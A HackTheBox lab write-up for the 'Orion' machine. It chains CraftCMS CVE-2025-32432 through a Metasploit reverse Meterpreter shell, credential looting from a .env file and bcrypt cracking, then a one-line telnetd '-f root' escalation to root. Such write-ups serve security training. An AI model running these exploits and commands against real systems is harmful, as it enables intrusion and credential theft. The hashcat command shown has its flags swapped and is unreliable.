# **Orion - HackTheBox Writeup**

| **Detail** | **Info** |
| --- | --- |
| Machine | Orion |
| OS | Linux (Ubuntu) |
| Difficulty | Easy |
| Date Solved | 31 July 2026 |
| Link | [HTB-Orion](https://www.hackthebox.com/machines/orion) |

## Executive Summary
Orion is an Easy-rated Linux machine, which runs a web application made using CraftCMS. The website serves as a company profile for network architecture related services. Directory enumeration reveals an admin panel, which is shows that this machine is vulnerable to **CVE-2025-32432**. A pre-authentication RCE vulnerability on CraftCMS, exploitation using Metasploit to open a shell as ```www-data```. From there, the ```.env``` file contains a plaintext MySQL credential, which lead to an exposed bcrypt-hashed password in the database. After cracking the hash using Hashcat, access as user ```adam@orion.htb``` is granted. The credentials are reused in SSH login aswell, which contains the **User Flag**. Privilege escalation is possible through **CVE-2026-24061**, a `telnetd` vulnerability that allows unsanitized input to the `-f` argument, enabling a direct escalation of privilege to root.

## Tools Used
- **nmap** - Network exploration and port scanning.
- **gobsuter** - Web directory enumeration.
- **Metasploit** - Exploitation framework (specifically for CVE-2025-32432)
- **MySQL** - Database access
- **hashcat** - Password hash cracking

## Reconnaissance
As usual, I used nmap to do a full port scan with service and OS detection on the target machine.

```bash
nmap -p- -O -sV -T4 10.129.18.127
```

```
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The scan reveals two open services, a web application and SSH.

To open the web app, I have to map the IP locally first.

```bash
echo "10.129.18.127 orion.htb" | sudo tee -a /etc/hosts
```

The web app shows the profile page of a company called Orion, which offers services related to network infrastructure.

![Company Profile](images/1.png)

There is an input form in the Contact Page, however it isn't active and not connected to any backend when checked with BurpSuite.

## Enumeration
Used gobuster to enumerate hidden directories and paths.

```bash
gobuster dir -u http://orion.htb -w /usr/share/wordlists/dirb/common.txt
```

```
.git/HEAD            (Status: 403) [Size: 162]
.hta                 (Status: 403) [Size: 162]
.htaccess            (Status: 403) [Size: 162]
.htpasswd            (Status: 403) [Size: 162]
admin                (Status: 302) [Size: 0] [--> http://orion.htb/admin/login]
assets               (Status: 301) [Size: 178] [--> http://orion.htb/assets/]
index                (Status: 200) [Size: 12272]
index.html           (Status: 200) [Size: 9689]
index.php            (Status: 200) [Size: 12272]
logout               (Status: 302) [Size: 0] [--> http://orion.htb/]
Progress: 4613 / 4613 (100.00%)
```

From the directory scan, gobuster managed to discover an admin login page at ```http://orion.htb/admin/login```.

![Admin Login Page](images/2.png)

The admin login page is accessible and requires credentials.

## Exploitation
Initially, I tried several quick exploitation attempts on the login page with methods such as SQL injection queries and HTTP headers manipulation via BurpSuite. However, none of them succeeded.

On the admin login page, I noticed the web is made using CraftCMS. A developer friendly content management system that allows someone to build custom websites without coding, similar to the likes of Wordpress.

When searching for CVEs related to CraftCMS, I came across **CVE-2025-32432**.

**CVE-2025-32432** is a **PHP object deserialization vulnerability** in CraftCMS's asset transform generation endpoint. It works by:
1. Extracting a CSRF token from the admin login page (no authentication required)
2. Sending a crafted JSON payload to `admin/actions/assets/generate-transform`
3. Abusing PHP's object deserialization to trigger arbitrary PHP function calls through a Guzzle `FnStream` or Yii2 `PhpManager` gadget chain

A Python PoC script was first used to confirm the vulnerability by triggering `phpinfo()`:

```bash
┌──(root㉿kali)-[/home/kali]
└─# python3 craftcve.py -u http://orion.htb                                        
[*] Testing single target: http://orion.htb
[*] Starting scan with 5 threads
[*] Testing http://orion.htb
[+] VULNERABLE: http://orion.htb
    CRAFT_DB_DATABASE: orion
    HOME Directory: /var/www

=== SCAN SUMMARY ===
Total URLs scanned: 1
Vulnerable sites: 1
Detailed results saved to vulnerable.txt
                                                                                                        
┌──(root㉿kali)-[/home/kali]
└─# cat vulnerable.txt
url,craft_db_database,home_directory
http://orion.htb,orion,/var/www
```

The CraftCMS's database is revealed as well as its home directory location. This proves that the target is indeed vulnerable.

The results confirmed that the target is indeed vulnerable. However, several manual attempts to actual command execution through the Python script failed. PHP command execution functions like (```exec```, ```system```, ```shell_exec```, ```passthru```) were all disabled.

The Metasploit module for this CVE uses a different approach: it delivers a **PHP Meterpreter payload in-memory** rather than relying on OS execution functions, bypassing the restriction entirely.

```bash
#  Name                                                       Disclosure Date  Rank       Check  Description
-  ----                                                       ---------------  ----       -----  -----------
0  exploit/linux/http/craftcms_preauth_rce_cve_2025_32432     2025-04-14       excellent  Yes    Craft CMS Image Transform Preauth RCE (CVE-2025-32432)
1   \_ target: PHP In-Memory                              .                .          .      .
2   \_ target: Unix/Linux Command Shell                   .                .          .      .
``` 

In Metasploit, I only need to ```set rhosts orion.htb``` and ```set lhosts 10.10.16.133```, which is the target machine's address and my local ```<tun0-ip>``` respectively. Afterwards, I ran the exploit.

```bash
[*] Started reverse TCP handler on 10.10.16.133:4444 
[*] Running automatic check ("set AutoCheck false" to disable)
[+] Leaked session.save_path: /var/lib/php/sessions
[+] The target is vulnerable. Session path leaked
[*] Injecting stub & triggering payload...
[*] Sending stage (42137 bytes) to 10.129.18.127
[*] Meterpreter session 1 opened (10.10.16.133:4444 -> 10.129.18.127:59094) at 2026-07-31 05:47:20 -0400
```

## Privilege Escalation
I used meterpreter to start a shell and upgrade privilege.

```bash
meterpreter > shell
Process 2148 created.
Channel 3 created.
script /dev/null -c /bin/bash
Script started, output log file is '/dev/null'.
www-data@orion:~/html/craft$ 
```

From here on, I navigate the directories, and read the .env file. The file contained MySQL credentials.

```
...
CRAFT_SECURITY_KEY=RRS86F6i2JQKdC6kfEI7frVxA47WVMx8
CRAFT_DEV_MODE=true
CRAFT_ALLOW_ADMIN_CHANGES=true
CRAFT_DISALLOW_ROBOTS=true
CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=orion
CRAFT_DB_USER=root
CRAFT_DB_PASSWORD=SuperSecureCraft123Pass!
CRAFT_DB_SCHEMA=
CRAFT_DB_TABLE_PREFIX=
...
```

Signed in MySQL database with the credentials. 

```bash
mysql -u root -p orion
```

Listing out all the tables found in the database. Out of all the tables, the ```users``` table is most relevant.

```sql
show tables;
+----------------------------+
| Tables_in_orion            |
+----------------------------+
...
| users                      |
...
+----------------------------+
66 rows in set (0.001 sec)
```

Next, I query to print out everything on table ```users```.
```sql
MariaDB [orion]> select * from users;
+----+---------+------------------+--------+---------+--------+-----------+-------+----------+----------+-----------+----------+----------------+--------------------------------------------------------------+---------------------+--------------------+-------------------------+-------------------+----------------------+-------------+--------------+------------------+----------------------------+-----------------+-----------------------+------------------------+---------------------+---------------------+
| id | photoId | affiliatedSiteId | active | pending | locked | suspended | admin | username | fullName | firstName | lastName | email          | password                                                     | lastLoginDate       | lastLoginAttemptIp | invalidLoginWindowStart | invalidLoginCount | lastInvalidLoginDate | lockoutDate | hasDashboard | verificationCode | verificationCodeIssuedDate | unverifiedEmail | passwordResetRequired | lastPasswordChangeDate | dateCreated         | dateUpdated         |
+----+---------+------------------+--------+---------+--------+-----------+-------+----------+----------+-----------+----------+----------------+--------------------------------------------------------------+---------------------+--------------------+-------------------------+-------------------+----------------------+-------------+--------------+------------------+----------------------------+-----------------+-----------------------+------------------------+---------------------+---------------------+
|  1 |    NULL |             NULL |      1 |       0 |      0 |         0 |     1 | admin    | NULL     | NULL      | NULL     | adam@orion.htb | $2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS | 2026-03-12 11:25:04 | NULL               | NULL                    |              NULL | NULL                 | NULL        |            1 | NULL             | NULL                       | NULL            |                     0 | 2026-03-12 11:24:51    | 2026-03-06 11:24:45 | 2026-03-12 11:25:04 |
+----+---------+------------------+--------+---------+--------+-----------+-------+----------+----------+-----------+----------+----------------+--------------------------------------------------------------+---------------------+--------------------+-------------------------+-------------------+----------------------+-------------+--------------+------------------+----------------------------+-----------------+-----------------------+------------------------+---------------------+---------------------+
1 row in set (0.000 sec)
```

The password uses a **bcrypt** hash, since it has the iconic ```$2y$``` prefix.

Using hashcat to crack the hash.
```bash
hashcat -m 0 -a 3200 pass.txt /usr/shared/wordlists/rockyou.txt
```

Cracked password: ```darkangel```

I logged in the admin dashboard and gained access to the page. However, the admin dashboard has nothing that leads to the user flag and root flag.

![Admin Dashboard](images/3.png)

The credentials were reused in SSH. 
```bash
ssh adam@orion.htb
```
Login suceeded and **user flag** is retrieved.

![User Flag](images/4.png)

With access to SSH as ```adam```, I navigated the directories, as well as enumerating internal network services.

I used ```ss -tulpn``` to reveal all types of ports (UDP, TCP, etc).

```bash
Netid    State     Recv-Q     Send-Q         Local Address:Port         Peer Address:Port    Process    
udp      UNCONN    0          0              127.0.0.53%lo:53                0.0.0.0:*                  
udp      UNCONN    0          0                    0.0.0.0:68                0.0.0.0:*                  
tcp      LISTEN    0          80                 127.0.0.1:3306              0.0.0.0:*                  
tcp      LISTEN    0          4096           127.0.0.53%lo:53                0.0.0.0:*                  
tcp      LISTEN    0          10                 127.0.0.1:23                0.0.0.0:*                  
tcp      LISTEN    0          511                  0.0.0.0:80                0.0.0.0:*                  
tcp      LISTEN    0          128                  0.0.0.0:22                0.0.0.0:*                  
tcp      LISTEN    0          128                     [::]:22                   [::]:* 
```

The results show port 23 is listening to localhost only. This port is standard for **Telnet**, a network protocol that allows users to access server's terminal directly.

The **Telnet** is version 2.7 and is vulnerable to **CVE-2026-24061**.

After reading the CVE, I find that this vulnerability is really simple to exploit. This vulnerability exists because telnetd passes user-supplied input to the ```-f``` argument without any sanitization or validation. The ```-f``` flag in telnet specifies an autologin username, and passing ```-f root``` causes telnetd to authenticate directly as root without a password.

Gained root access using this command:
```bash
USER='-f root' telnet -a 127.0.0.1
```

```bash
root@orion:~# whoami
root
```

![Root Flag](images/5.png)

## References
- [CVE-2025-32432 - CraftCMS Pre-Auth RCE](https://nvd.nist.gov/vuln/detail/CVE-2025-32432)
- [CVE-2026-24061 - Telnetd Privilege Escalation](https://www.offsec.com/blog/cve-2026-24061/)